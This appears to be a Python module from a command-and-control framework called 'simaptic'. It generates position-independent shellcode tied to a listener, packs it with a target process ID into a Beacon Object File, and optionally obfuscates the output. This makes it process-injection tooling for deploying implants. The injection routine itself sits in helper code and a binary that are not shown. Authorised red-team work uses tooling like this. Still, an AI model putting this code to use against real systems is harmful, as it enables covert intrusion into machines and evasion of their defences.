import base64

from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.utils.bof_packer import Packer
from simaptic.server.utils.shellcode_compiler import generate_pic_shellcode


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        listener_name = context.params["Listener"]
        language = context.params["Language"]
        pid = int(context.params.get("Pid", "0") or "0")

        shellcode = generate_pic_shellcode(context.main_menu, listener_name, language)
        if not shellcode:
            return ModuleResult(data="", error="Failed to generate PIC shellcode for listener")

        bof_data = context.read_source_bytes(context.module.bof.x64)
        b64_bof_data = base64.b64encode(bof_data).decode("utf-8")

        packer = Packer()
        packer.addint(pid)
        packer.addbytes(shellcode)

        output = context.main_menu.modulesv2.format_bof_output(
            bof_data_b64=b64_bof_data,
            hex_data=packer.getbuffer_data(),
            beacon_language=context.beacon_language,
            obfuscate=context.obfuscate,
        )
        if isinstance(output, ModuleResult):
            return output
        return ModuleResult(data=output)
